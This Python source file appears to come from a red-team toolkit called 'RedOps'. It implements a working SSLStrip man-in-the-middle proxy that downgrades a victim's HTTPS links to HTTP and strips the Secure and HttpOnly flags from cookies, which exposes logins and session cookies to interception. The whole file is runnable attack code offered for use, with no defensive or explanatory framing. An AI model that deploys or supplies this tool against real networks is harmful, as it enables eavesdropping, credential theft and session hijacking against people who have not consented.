#!/usr/bin/env python3
"""Minimal SSLStrip proxy for RedOps (stdlib only).

Listens for plain HTTP traffic (after iptables redirects :80 here), fetches
the original resource over HTTPS (falling back to HTTP) and rewrites every
https:// link to http:// so the victim's browser never upgrades. Secure
cookie flags are stripped.

This is a compact re-implementation for Termux where the classic `sslstrip`
package may be unavailable. For production use, prefer the full tool if the
operator installs it.

Usage:
  sslstrip.py --listen 8080
"""

import argparse
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

HOP_BY_HOP = {
    "connection", "keep-alive", "proxy-authenticate", "proxy-authorization",
    "te", "trailers", "transfer-encoding", "upgrade", "content-encoding",
}

HTTPS_LINK_RE = re.compile(rb"https://", re.IGNORECASE)
SECURE_COOKIE_RE = re.compile(r";\s*secure", re.IGNORECASE)
HTTPONLY_COOKIE_RE = re.compile(r";\s*httponly", re.IGNORECASE)


def rewrite_body(data: bytes) -> bytes:
    return HTTPS_LINK_RE.sub(b"http://", data)


class StripHandler(BaseHTTPRequestHandler):
    server_version = "RedOpsSSLStrip/0.1"
    protocol_version = "HTTP/1.0"

    def _handle(self, method: str):
        # path may be absolute-form (http://host/path) or origin-form (/path)
        url = self.path
        host = self.headers.get("Host", "")
        if url.startswith("http://") or url.startswith("https://"):
            parsed = urllib.parse.urlsplit(url)
            host = parsed.netloc or host
            url = parsed.path or "/"
            if parsed.query:
                url += "?" + parsed.query
        if not host:
            self.send_error(400, "missing Host")
            return

        last_err = None
        for scheme in ("https", "http"):
            try:
                req = urllib.request.Request(
                    f"{scheme}://{host}{url}", method=method,
                    headers={"User-Agent": self.headers.get("User-Agent", "Mozilla/5.0"),
                             "Accept": self.headers.get("Accept", "*/*")},
                    data=(self.rfile.read(int(self.headers.get("Content-Length", 0)))
                          if method == "POST" and self.headers.get("Content-Length")
                          else None),
                )
                with urllib.request.urlopen(req, timeout=15) as resp:
                    body = rewrite_body(resp.read())
                    self.send_response(resp.status)
                    for key, value in resp.headers.items():
                        if key.lower() in HOP_BY_HOP:
                            continue
                        if key.lower() == "set-cookie":
                            value = HTTPONLY_COOKIE_RE.sub("",
                                      SECURE_COOKIE_RE.sub("", value))
                        self.send_header(key, value)
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)
                    return
            except (urllib.error.URLError, OSError) as exc:
                last_err = exc
        self.send_error(502, f"upstream fetch failed: {last_err}")

    def do_GET(self):
        self._handle("GET")

    def do_POST(self):
        self._handle("POST")

    def do_HEAD(self):
        self._handle("HEAD")

    def log_message(self, fmt, *args):
        sys.stdout.write("[sslstrip] %s\n" % (fmt % args))
        sys.stdout.flush()


def main():
    ap = argparse.ArgumentParser(description="RedOps minimal sslstrip")
    ap.add_argument("--listen", type=int, default=8080)
    ap.add_argument("--bind", default="0.0.0.0")
    args = ap.parse_args()

    server = ThreadingHTTPServer((args.bind, args.listen), StripHandler)
    print(f"[sslstrip] listening on {args.bind}:{args.listen}")
    sys.stdout.flush()
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()


if __name__ == "__main__":
    main()
